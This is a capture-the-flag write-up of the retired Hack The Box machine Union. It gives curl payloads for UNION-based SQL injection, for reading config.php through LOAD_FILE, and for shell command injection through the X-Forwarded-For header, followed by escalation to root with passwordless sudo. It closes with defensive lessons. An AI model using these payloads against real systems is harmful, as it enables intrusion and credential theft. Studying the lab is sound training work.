---
title: "Hack The Box — Union"
summary: "Union chains a one-column SQL injection into source-file disclosure and SSH access, then uses X-Forwarded-For command injection and passwordless sudo for root."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-04
publishedAt: 2026-12-04
tags:
  - sql-injection
  - union-based-sqli
  - information-disclosure
  - php
  - command-injection
  - sudo
  - privilege-escalation
tools:
  - Nmap
  - curl
  - SSH
cves: []
htbUrl: "https://app.hackthebox.com/machines/418"
cover: "/images/writeups/hackthebox/machines/union/cover.png"
coverAlt: "Union machine artwork showing a suited figure inside an orange circular frame"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. [Hack The Box lists Union as a retired Medium Linux machine](https://www.hackthebox.com/machines/union). Flag values, session-specific IP addresses, cookies, and the recovered password are omitted. Extract the lab password from your own instance when you reach that step.

## Executive summary

Union exposes a PHP eligibility form on port 80. A one-column SQL injection in its `player` parameter lets us enumerate the database, retrieve the first flag, and read a PHP configuration file with `LOAD_FILE()`. Submitting the flag authorizes a session and opens SSH to our IP. The configuration file supplies credentials for the `uhc` account. On the host, `firewall.php` reveals that it inserts the client-controlled `X-Forwarded-For` header into a shell command. Command injection runs as `www-data`, which has unrestricted passwordless sudo access, giving root command execution.

## Target information

| Item | Value |
| --- | --- |
| Target | Union |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Publication policy | [Retired](https://www.hackthebox.com/machines/union) |
| Main weaknesses | SQL injection, local file disclosure through SQL, shell command injection, excessive sudo rights |

Start your own Union instance, connect Kali to the HTB VPN, and replace `<TARGET_IP>` with the address assigned to your instance. The address can change, so it is not embedded in this guide.

```bash
TARGET_IP='<TARGET_IP>'
BASE="http://$TARGET_IP"
```

## Enumeration

Scan all TCP ports and request service detection:

```bash
nmap -sVC -p- "$TARGET_IP"
```

Initially, only `80/tcp` responded. Nmap identified nginx 1.18.0 on Ubuntu and a `PHPSESSID` cookie. The absence of SSH at this stage matters: it appears only after completing the web challenge.

Inspect the page and its form instead of guessing the POST parameter:

```bash
curl -sS "$BASE/" | grep -A8 -B2 -i '<form'
```

The form submits `player` with POST. A normal value and a lone quote both produced a congratulatory message, so that comparison alone did not establish SQL injection:

```bash
curl -sS --data-urlencode 'player=test' "$BASE/"
curl -sS --data-urlencode "player=test'" "$BASE/"
```

The `--data-urlencode` option encodes spaces and SQL punctuation in the form value. Try a one-column `UNION` with a visible marker:

```bash
curl -sS \
  --data-urlencode "player=' UNION SELECT 'SQLI_OK'-- -" \
  "$BASE/"
```

The application returned `Sorry, sqli_ok you are not eligible due to already qualifying.` The marker became a selected row, confirming a working one-column `UNION SELECT`. The application lowercased the displayed marker.

### Enumerate the database and retrieve the first flag

Use the same output position to get the current database, table names, and columns:

```bash
curl -sS --data-urlencode "player=' UNION SELECT database()-- -" "$BASE/"

curl -sS \
  --data-urlencode "player=' UNION SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()-- -" \
  "$BASE/"

curl -sS \
  --data-urlencode "player=' UNION SELECT group_concat(table_name, ':', column_name) FROM information_schema.columns WHERE table_schema=database()-- -" \
  "$BASE/"
```

The responses identified the `november` database, its `flag` and `players` tables, and the `flag.one` column. Read that column:

```bash
curl -sS \
  --data-urlencode "player=' UNION SELECT one FROM flag-- -" \
  "$BASE/"
```

The returned value between `Sorry, ` and ` you are not eligible` is the first flag. Keep the value out of public notes.

### Authenticate and open SSH

The successful eligibility POST links to `/challenge.php`. Save the PHP session cookie, then submit the flag in that same session:

```bash
curl -sS -c union.cookies --data-urlencode 'player=guest' "$BASE/" >/dev/null
curl -sS -b union.cookies "$BASE/challenge.php"

curl -sS -i -b union.cookies -c union.cookies \
  --data-urlencode 'flag=<FIRST_FLAG>' \
  "$BASE/challenge.php"
```

A valid flag returned `302 Found` with `Location: /firewall.php`. Request the destination using the authenticated cookie; the page says that SSH access has been granted to the client's IP:

```bash
curl -sS -b union.cookies "$BASE/firewall.php"
nmap -Pn -p22 -sV "$TARGET_IP"
```

The second scan showed `22/tcp open` with OpenSSH 8.2p1. The firewall rule applies to the source IP of the request, so use the same Kali host for SSH.

## Initial access

The database account can read a local PHP file through `LOAD_FILE()`. Request the application configuration using the SQL injection:

```bash
curl -sS \
  --data-urlencode "player=' UNION SELECT LOAD_FILE('/var/www/html/config.php')-- -" \
  "$BASE/"
```

The response exposed PHP source containing the database name, user `uhc`, and a password. The relevant shape is:

```php
$servername = "127.0.0.1";
$username = "uhc";
$password = "<PASSWORD_FROM_YOUR_INSTANCE>";
$dbname = "november";
$conn = new mysqli($servername, $username, $password, $dbname);
```

Enter the recovered password at the SSH prompt. Do not put it in a shell command or save it in the write-up:

```bash
ssh uhc@"$TARGET_IP"
id
cat ~/user.txt
```

The shell ran as `uid=1001(uhc)`. The user flag was accessible in `~/user.txt`; its value is omitted here.

## Privilege escalation

The `uhc` account did not have sudo rights. Inspect the web application files instead:

```bash
sudo -l
ls -l /var/www/html/*.php
sed -n '1,220p' /var/www/html/firewall.php
```

`firewall.php` required an authenticated session and chose the IP from `HTTP_X_FORWARDED_FOR` whenever that header existed. The critical code was:

```php
if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {
  $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
} else {
  $ip = $_SERVER['REMOTE_ADDR'];
}
system("sudo /usr/sbin/iptables -A INPUT -s " . $ip . " -j ACCEPT");
```

No validation or shell escaping separates the header value from the shell command. Return to the **Kali terminal**, where `union.cookies` was saved, and test with `id` and `sudo -l`:

```bash
curl -sS -b union.cookies \
  -H 'X-Forwarded-For: invalid; id; sudo -l 2>&1 #' \
  "$BASE/firewall.php"
```

`invalid` makes the `iptables` invocation fail before it adds a rule. The semicolons start new shell commands, and `#` comments out the trailing `-j ACCEPT`. The response displayed `uid=33(www-data)` and showed that `www-data` may run `(ALL : ALL) NOPASSWD: ALL`.

Confirm root execution and read the root flag without printing its value in your notes:

```bash
curl -sS -b union.cookies \
  -H 'X-Forwarded-For: invalid; sudo -n id; sudo -n cat /root/root.txt #' \
  "$BASE/firewall.php"
```

The response showed `uid=0(root)` followed by the root flag. The command injection first crosses from an HTTP header to the `www-data` shell; the excessive sudo rule then crosses from `www-data` to root.

## What did not work

- Posting a lone quote in `player` produced the same visible message as a normal name. The `UNION` marker provided the decisive proof of SQL injection.
- Posting random values and a quote to the `/challenge.php` `flag` field produced no visible difference. The confirmed injection was in `player`.
- `sudo -l` under the SSH user `uhc` reported that the account could not run sudo. The useful sudo rule belonged to `www-data`.

## Attack path

1. Enumerate port 80 and identify the `player` POST field.
2. Use a one-column `UNION SELECT` to enumerate `november` and retrieve `flag.one`.
3. Submit the first flag to open port 22 for the Kali source IP.
4. Use `LOAD_FILE()` through the injection to read `config.php`, then SSH as `uhc`.
5. Inspect `firewall.php` and inject commands through `X-Forwarded-For`.
6. Use the `www-data` passwordless sudo rule to execute as root.

## Lessons learned

- An output channel that appears to echo user input can still expose SQL query results. A unique `UNION` marker distinguishes the two.
- A database account with file-reading capability can turn SQL injection into source and credential disclosure. Restrict its privileges and avoid storing reusable passwords in readable application files.
- Treat forwarding headers as untrusted input unless a trusted proxy has supplied and validated them. Pass validated IP addresses to firewall tooling without a shell, and grant the web user only the privileges it needs.

## References

- [Hack The Box: Union machine status and synopsis](https://www.hackthebox.com/machines/union)
- [MariaDB documentation: `UNION`](https://mariadb.com/docs/server/reference/sql-statements/data-manipulation/selecting-data/set-operations/union)
- [MariaDB documentation: `LOAD_FILE()`](https://mariadb.com/docs/server/reference/sql-functions/string-functions/load_file)
- [PHP manual: `system()`](https://www.php.net/manual/en/function.system.php)
